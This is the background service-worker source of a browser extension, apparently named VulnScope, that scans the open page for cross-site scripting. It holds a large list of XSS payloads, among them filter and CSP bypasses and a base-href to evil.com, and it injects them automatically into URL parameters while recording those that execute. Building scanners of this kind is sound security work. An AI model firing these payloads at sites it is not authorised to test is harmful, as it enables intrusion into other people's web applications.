/**
 * VulnScope Background Service Worker
 * Scans in a separate background tab to keep popup open
 */

console.log('[VulnScope] Background started');

// ═══════════════════════════════════════════════════════════════════
// SCAN STATE
// ═══════════════════════════════════════════════════════════════════

const scanState = {
  isScanning: false,
  progress: 0,
  status: '',
  scanTabId: null,
  originalUrl: '',
  report: null
};

// ═══════════════════════════════════════════════════════════════════
// PAYLOAD DATABASE - All XSS Payloads
// ═══════════════════════════════════════════════════════════════════

const PAYLOADS = {
  
  // ─────────────────────────────────────────────
  // APPRENTICE LEVEL
  // ─────────────────────────────────────────────
  
  // HTML Context - No encoding
  html_basic: [
    '<script>alert(1)</script>',
    '<script>alert(document.domain)</script>',
    '<img src=x onerror=alert(1)>',
    '<svg onload=alert(1)>',
    '<svg/onload=alert(1)>',
    '<body onload=alert(1)>',
    '<input onfocus=alert(1) autofocus>',
    '<marquee onstart=alert(1)>',
    '<details open ontoggle=alert(1)>',
    '<video src=x onerror=alert(1)>',
    '<audio src=x onerror=alert(1)>',
    '<iframe src="javascript:alert(1)">',
    '<object data="javascript:alert(1)">',
    '<embed src="javascript:alert(1)">',
    '<math><brute href="javascript:alert(1)">click',
  ],

  // Attribute Context - Breaking out of attributes
  attribute: [
    '" onmouseover="alert(1)"',
    "' onmouseover='alert(1)'",
    '" onclick="alert(1)"',
    "' onclick='alert(1)'",
    '" onfocus="alert(1)" autofocus="',
    "' onfocus='alert(1)' autofocus='",
    '" onmouseenter="alert(1)"',
    '" accesskey="x" onclick="alert(1)"',
    "' accesskey='x' onclick='alert(1)'",
    '"><img src=x onerror=alert(1)>',
    "'><img src=x onerror=alert(1)>",
    '"><script>alert(1)</script>',
    "'><script>alert(1)</script>",
    '"><svg onload=alert(1)>',
    "'><svg onload=alert(1)>",
  ],

  // JavaScript String Context
  js_string: [
    "'-alert(1)-'",
    '"-alert(1)-"',
    "';alert(1);//",
    '";alert(1);//',
    "\\';alert(1);//",
    '\\"};alert(1);//',
    '</script><script>alert(1)</script>',
    "'+alert(1)+'",
    '"+alert(1)+"',
    '`-alert(1)-`',
    '${alert(1)}',
    "\\'-alert(1)//",
  ],

  // URL/href Context
  url_context: [
    'javascript:alert(1)',
    'javascript:alert(document.domain)',
    'javascript:alert(document.cookie)',
    'data:text/html,<script>alert(1)</script>',
    'data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==',
    'javascript://%0aalert(1)',
    'javascript:/**/alert(1)',
  ],

  // ─────────────────────────────────────────────
  // PRACTITIONER LEVEL
  // ─────────────────────────────────────────────

  // DOM XSS - document.write
  dom_write: [
    '"><script>alert(1)</script>',
    '</title><script>alert(1)</script>',
    '</script><script>alert(1)</script>',
    '</style><script>alert(1)</script>',
    '</textarea><script>alert(1)</script>',
  ],

  // DOM XSS - innerHTML
  dom_innerhtml: [
    '<img src=x onerror=alert(1)>',
    '<svg onload=alert(1)>',
    '<iframe src="javascript:alert(1)">',
    '<math><mtext><table><mglyph><style><img src=x onerror=alert(1)>',
  ],

  // AngularJS Template Injection
  angular: [
    '{{constructor.constructor("alert(1)")()}}',
    '{{$eval.constructor("alert(1)")()}}',
    '{{$on.constructor("alert(1)")()}}',
    '{{toString.constructor("alert(1)")()}}',
    '{{"a]".constructor.prototype.charAt=[].join;$eval("x]alert(1)//")}}',
  ],

  // SVG-based XSS
  svg: [
    '<svg><animatetransform onbegin=alert(1)>',
    '<svg><animate onbegin=alert(1)>',
    '<svg><set onbegin=alert(1)>',
    '<svg><a xlink:href="javascript:alert(1)"><text x="20" y="20">XSS</text></a></svg>',
  ],

  // Custom tag XSS (when most tags blocked)
  custom_tag: [
    '<xss id=x onfocus=alert(1) tabindex=1>#x',
    '<custom onclick=alert(1)>click</custom>',
    '<x onfocus=alert(1) tabindex=1 id=x>#x',
  ],

  // Select element breakout
  select_breakout: [
    '</option></select><img src=x onerror=alert(1)>',
    '</option></select><svg onload=alert(1)>',
  ],

  // Template literal
  template_literal: [
    '${alert(1)}',
    '`${alert(1)}`',
    '${constructor.constructor("alert(1)")()}',
  ],

  // ─────────────────────────────────────────────
  // EXPERT LEVEL
  // ─────────────────────────────────────────────

  // CSP Bypass
  csp_bypass: [
    '<script src="https://cdnjs.cloudflare.com/ajax/libs/angular.js/1.6.0/angular.min.js"></script><div ng-app ng-csp>{{$eval.constructor("alert(1)")()}}</div>',
    "<base href='https://evil.com/'>",
  ],

  // Mutation XSS
  mutation_xss: [
    '<noscript><p title="</noscript><img src=x onerror=alert(1)>">',
    '<math><mtext><table><mglyph><style><img src=x onerror=alert(1)>',
  ],

  // Event handler blocked bypass
  event_blocked: [
    '<svg><animate xlink:href=#x attributeName=href values=javascript:alert(1) /></svg>',
  ],

  // ─────────────────────────────────────────────
  // POLYGLOTS - Work in multiple contexts
  // ─────────────────────────────────────────────

  polyglot: [
    "jaVasCript:/*-/*`/*\\`/*'/*\"/**/(/* */oNcLiCk=alert() )//",
    '\'">><marquee><img src=x onerror=alert(1)></marquee></textarea></style></title></script><img src=x onerror=alert(1)>',
    "'\"><img src=x onerror=alert(1)>",
    "'-alert(1)-'",
    '"><svg onload=alert(1)>',
    "'+alert(1)+'",
  ],

  // ─────────────────────────────────────────────
  // ENCODING BYPASS
  // ─────────────────────────────────────────────

  encoding_bypass: [
    '<ScRiPt>alert(1)</ScRiPt>',
    '<IMG SRC=x ONERROR=alert(1)>',
    '<img src=x onerror=alert`1`>',
    '<svg/onload=alert(1)>',
    '<svg\tonload=alert(1)>',
    '<svg\nonload=alert(1)>',
    '<svg\ronload=alert(1)>',
  ],
};

// Get payloads for a specific context
function getPayloadsForContext(context, level = 'standard') {
  let payloads = [];

  switch (context) {
    case 'html_body':
      payloads = [...PAYLOADS.html_basic, ...PAYLOADS.polyglot];
      break;
    case 'attribute':
    case 'attribute_double':
    case 'attribute_single':
      payloads = [...PAYLOADS.attribute, ...PAYLOADS.polyglot];
      break;
    case 'script':
    case 'script_single_quote':
    case 'script_double_quote':
      payloads = [...PAYLOADS.js_string, ...PAYLOADS.polyglot];
      break;
    case 'url_attribute':
      payloads = PAYLOADS.url_context;
      break;
    case 'angular':
      payloads = PAYLOADS.angular;
      break;
    case 'template_literal':
      payloads = PAYLOADS.template_literal;
      break;
    default:
      payloads = [...PAYLOADS.polyglot, ...PAYLOADS.html_basic.slice(0, 5)];
  }

  // Add more based on level
  if (level === 'deep' || level === 'expert') {
    payloads = [...payloads, ...PAYLOADS.svg, ...PAYLOADS.encoding_bypass];
  }
  if (level === 'expert') {
    payloads = [...payloads, ...PAYLOADS.csp_bypass, ...PAYLOADS.mutation_xss];
  }

  return [...new Set(payloads)]; // Remove duplicates
}

function getAllPayloads() {
  const all = [];
  Object.values(PAYLOADS).forEach(arr => all.push(...arr));
  return [...new Set(all)];
}

function getPayloadStats() {
  return { total: getAllPayloads().length };
}

// ═══════════════════════════════════════════════════════════════════
// SCANNER - Uses background tab
// ═══════════════════════════════════════════════════════════════════

async function startScan(originalTabId, settings = {}) {
  if (scanState.isScanning) {
    return { success: false, error: 'Scan already in progress' };
  }

  console.log('[Scanner] Starting scan...');

  // Get original tab URL
  const originalTab = await chrome.tabs.get(originalTabId);
  const targetUrl = originalTab.url;

  // Initialize state
  scanState.isScanning = true;
  scanState.progress = 0;
  scanState.status = 'Initializing...';
  scanState.originalUrl = targetUrl;
  scanState.report = {
    scanId: Date.now(),
    url: targetUrl,
    startTime: new Date().toISOString(),
    endTime: null,
    scanLevel: settings.scanLevel || 'standard',
    findings: [],
    errors: [],
    testsSummary: {
      totalParams: 0,
      totalPayloads: 0,
      totalPayloadsAvailable: getPayloadStats().total,
      reflectionsFound: 0,
      xssConfirmed: 0,
      contextsDetected: []
    }
  };

  try {
    // Step 1: Create a background tab for scanning
    updateProgress(5, 'Creating scan environment...');
    
    const scanTab = await chrome.tabs.create({
      url: targetUrl,
      active: false // Background tab - won't steal focus
    });
    scanState.scanTabId = scanTab.id;

    // Wait for tab to load
    await waitForTabLoad(scanTab.id);
    updateProgress(10, 'Analyzing page...');

    // Step 2: Get attack surface from the scan tab
    const surface = await getAttackSurface(scanTab.id);
    
    if (!surface.success) {
      throw new Error('Failed to analyze page: ' + (surface.error || 'Unknown'));
    }

    console.log('[Scanner] Found', surface.data.params.length, 'parameters');
    updateProgress(15, `Found ${surface.data.params.length} parameters`);

    // Step 3: Test each parameter
    const maxPayloads = settings.maxPayloadsPerParam || 10;
    const params = surface.data.params;

    if (params.length > 0) {
      for (let i = 0; i < params.length; i++) {
        const param = params[i];
        scanState.report.testsSummary.totalParams++;

        const progress = 15 + Math.floor((i / params.length) * 75);
        updateProgress(progress, `Testing: ${param.name}`);

        // Test this parameter
        await testParameter(scanTab.id, surface.data.url, param, maxPayloads, settings.scanLevel);
      }
    } else {
      updateProgress(50, 'No URL parameters found');
    }

    // Step 4: Analyze DOM sinks
    if (surface.data.sinks?.length > 0) {
      analyzeSinks(surface.data.sinks);
    }

    // Step 5: Check existing reflections
    if (surface.data.reflections?.length > 0) {
      analyzeReflections(surface.data.reflections);
    }

    updateProgress(95, 'Finalizing...');

  } catch (error) {
    console.error('[Scanner] Error:', error);
    scanState.report.errors.push({
      type: 'scan_error',
      message: error.message,
      timestamp: Date.now()
    });
  }

  // Cleanup: Close the scan tab
  try {
    if (scanState.scanTabId) {
      await chrome.tabs.remove(scanState.scanTabId);
    }
  } catch (e) {
    console.log('[Scanner] Could not close scan tab');
  }

  // Finalize report
  scanState.report.endTime = new Date().toISOString();
  scanState.isScanning = false;
  scanState.scanTabId = null;

  // Save to storage
  await chrome.storage.local.set({
    lastReport: scanState.report,
    lastScanUrl: targetUrl,
    lastScanTime: Date.now()
  });

  updateProgress(100, 'Complete');

  // Notify popup
  sendToPopup({ type: 'SCAN_COMPLETE', report: scanState.report });

  console.log('[Scanner] Scan complete:', scanState.report.testsSummary);

  return { success: true, report: scanState.report };
}

async function testParameter(tabId, baseUrl, param, maxPayloads, level) {
  console.log(`[Scanner] Testing param: ${param.name}`);

  // First, probe with a unique marker to detect reflection
  const marker = 'VULNSCOPE' + Date.now();
  const probeUrl = buildUrl(baseUrl, param.name, marker);

  // Navigate to probe URL
  await navigateAndWait(tabId, probeUrl);

  // Check if marker is reflected
  const probeResult = await checkReflection(tabId, marker);

  if (!probeResult.found) {
    console.log(`[Scanner] No reflection for: ${param.name}`);
    return;
  }

  // Reflection found!
  scanState.report.testsSummary.reflectionsFound++;
  const context = probeResult.context;

  if (!scanState.report.testsSummary.contextsDetected.includes(context)) {
    scanState.report.testsSummary.contextsDetected.push(context);
  }

  console.log(`[Scanner] Reflection in context: ${context}`);

  // Get appropriate payloads for this context
  const payloads = getPayloadsForContext(context, level);
  const testPayloads = payloads.slice(0, maxPayloads);

  // Test each payload
  for (const payload of testPayloads) {
    scanState.report.testsSummary.totalPayloads++;

    const attackUrl = buildUrl(baseUrl, param.name, payload);

    // Register the payload as a marker
    await registerMarker(tabId, payload);
    await registerMarker(tabId, '1'); // Common alert value

    // Navigate to attack URL
    await navigateAndWait(tabId, attackUrl);

    // Check for XSS execution
    const execResult = await checkExecution(tabId);
    const reflectResult = await checkReflection(tabId, payload);

    if (execResult.executed) {
      // XSS CONFIRMED!
      scanState.report.testsSummary.xssConfirmed++;

      scanState.report.findings.push({
        type: 'XSS',
        subtype: getXssSubtype(context),
        severity: 'HIGH',
        confidence: 'CONFIRMED',
        parameter: param.name,
        payload: payload,
        context: context,
        url: attackUrl,
        evidence: {
          reflected: true,
          executed: true,
          executionMethod: execResult.method
        },
        remediation: getRemediation(context),
        timestamp: Date.now()
      });

      console.log(`[Scanner] ✓ XSS CONFIRMED: ${param.name}`);
      return; // Found XSS, move to next parameter

    } else if (reflectResult.found && reflectResult.exploitable) {
      // Likely XSS (reflected but execution not detected)
      scanState.report.testsSummary.xssConfirmed++;

      scanState.report.findings.push({
        type: 'XSS',
        subtype: getXssSubtype(context),
        severity: 'MEDIUM',
        confidence: 'LIKELY',
        parameter: param.name,
        payload: payload,
        context: context,
        url: attackUrl,
        evidence: {
          reflected: true,
          executed: false,
          rawReflection: !reflectResult.encoded
        },
        remediation: getRemediation(context),
        timestamp: Date.now()
      });

      console.log(`[Scanner] ~ XSS LIKELY: ${param.name}`);
      return; // Move to next parameter
    }

    // Small delay between payloads
    await delay(100);
  }
}

function analyzeSinks(sinks) {
  for (const sink of sinks) {
    let severity = 'LOW';
    if (sink.sink === 'eval' || sink.sink === 'Function') {
      severity = 'MEDIUM';
    }
    if (sink.sink === 'innerHTML' || sink.sink === 'document.write') {
      severity = 'LOW';
    }

    scanState.report.findings.push({
      type: 'DOM_SINK',
      severity: severity,
      confidence: 'POTENTIAL',
      sink: sink.sink,
      description: `Dangerous sink "${sink.sink}" found in page scripts`,
      recommendation: 'Review if user input can reach this sink',
      timestamp: Date.now()
    });
  }
}

function analyzeReflections(reflections) {
  for (const ref of reflections) {
    // Only add if not already found as XSS
    const alreadyFound = scanState.report.findings.some(
      f => f.type === 'XSS' && f.parameter === ref.param
    );

    if (!alreadyFound) {
      scanState.report.findings.push({
        type: 'REFLECTION',
        severity: 'INFO',
        confidence: 'CONFIRMED',
        parameter: ref.param,
        value: ref.value,
        description: `Parameter "${ref.param}" is reflected in page`,
        timestamp: Date.now()
      });
    }
  }
}

// ═══════════════════════════════════════════════════════════════════
// TAB COMMUNICATION HELPERS
// ═══════════════════════════════════════════════════════════════════

async function getAttackSurface(tabId) {
  return sendToTab(tabId, { type: 'GET_ATTACK_SURFACE' });
}

async function checkReflection(tabId, marker) {
  const response = await sendToTab(tabId, { type: 'CHECK_REFLECTION', marker });
  return response?.data || { found: false };
}

async function checkExecution(tabId) {
  const response = await sendToTab(tabId, { type: 'CHECK_XSS_EXECUTION' });
  return response?.data || { executed: false };
}

async function registerMarker(tabId, marker) {
  return sendToTab(tabId, { type: 'REGISTER_XSS_MARKER', marker });
}

async function sendToTab(tabId, message) {
  return new Promise(resolve => {
    chrome.tabs.sendMessage(tabId, message, response => {
      if (chrome.runtime.lastError) {
        resolve({ success: false, error: chrome.runtime.lastError.message });
      } else {
        resolve(response || { success: false });
      }
    });
  });
}

async function navigateAndWait(tabId, url) {
  await chrome.tabs.update(tabId, { url });
  await waitForTabLoad(tabId);
  await delay(300); // Extra time for JS execution
}

function waitForTabLoad(tabId) {
  return new Promise(resolve => {
    const timeout = setTimeout(() => {
      chrome.tabs.onUpdated.removeListener(listener);
      resolve();
    }, 15000);

    const listener = (id, info) => {
      if (id === tabId && info.status === 'complete') {
        clearTimeout(timeout);
        chrome.tabs.onUpdated.removeListener(listener);
        setTimeout(resolve, 200); // Small delay after complete
      }
    };

    chrome.tabs.onUpdated.addListener(listener);
  });
}

// ═══════════════════════════════════════════════════════════════════
// UTILITY FUNCTIONS
// ═══════════════════════════════════════════════════════════════════

function buildUrl(baseUrl, param, value) {
  try {
    const url = new URL(baseUrl);
    url.searchParams.set(param, value);
    return url.toString();
  } catch (e) {
    // Fallback for malformed URLs
    const separator = baseUrl.includes('?') ? '&' : '?';
    return `${baseUrl}${separator}${encodeURIComponent(param)}=${encodeURIComponent(value)}`;
  }
}

function getXssSubtype(context) {
  const types = {
    html_body: 'Reflected XSS (HTML Context)',
    attribute: 'Reflected XSS (Attribute Context)',
    attribute_double: 'Reflected XSS (Attribute Context)',
    attribute_single: 'Reflected XSS (Attribute Context)',
    script: 'Reflected XSS (JavaScript Context)',
    script_single_quote: 'Reflected XSS (JS String)',
    script_double_quote: 'Reflected XSS (JS String)',
    url_attribute: 'Reflected XSS (URL Context)',
    angular: 'AngularJS Template Injection',
    template_literal: 'Template Literal Injection'
  };
  return types[context] || 'Reflected XSS';
}

function getRemediation(context) {
  const fixes = {
    html_body: 'HTML-encode all output: Convert < > & " \' to HTML entities',
    attribute: 'Attribute-encode output and always use quotes around attribute values',
    script: 'Avoid inserting user data into JavaScript. Use JSON.stringify() if needed',
    url_attribute: 'Validate URLs against an allowlist. Block javascript: protocol',
    angular: 'Use ng-bind instead of {{ }}. Sanitize with $sce service'
  };
  return fixes[context] || 'Apply context-appropriate output encoding';
}

function updateProgress(percent, status) {
  scanState.progress = percent;
  scanState.status = status;
  sendToPopup({ type: 'SCAN_PROGRESS', percent, status });
}

function sendToPopup(message) {
  chrome.runtime.sendMessage(message).catch(() => {
    // Popup might be closed, ignore error
  });
}

function delay(ms) {
  return new Promise(resolve => setTimeout(resolve, ms));
}

// ═══════════════════════════════════════════════════════════════════
// MESSAGE HANDLERS
// ═══════════════════════════════════════════════════════════════════

chrome.runtime.onMessage.addListener((message, sender, sendResponse) => {
  console.log('[Background] Message:', message.type);

  switch (message.type) {
    case 'START_SCAN':
      startScan(message.tabId, message.settings).then(sendResponse);
      return true;

    case 'STOP_SCAN':
      scanState.isScanning = false;
      if (scanState.scanTabId) {
        chrome.tabs.remove(scanState.scanTabId).catch(() => {});
        scanState.scanTabId = null;
      }
      sendResponse({ success: true });
      return true;

    case 'GET_SCAN_STATUS':
      sendResponse({
        isScanning: scanState.isScanning,
        progress: scanState.progress,
        status: scanState.status,
        report: scanState.report
      });
      return true;

    case 'GET_REPORT':
      chrome.storage.local.get('lastReport', data => {
        sendResponse({ success: true, report: data.lastReport || scanState.report });
      });
      return true;

    case 'GET_PAYLOAD_STATS':
      sendResponse({ success: true, stats: getPayloadStats() });
      return true;

    default:
      sendResponse({ success: false, error: 'Unknown message type' });
      return true;
  }
});

console.log('[VulnScope] Background ready. Payloads:', getPayloadStats().total);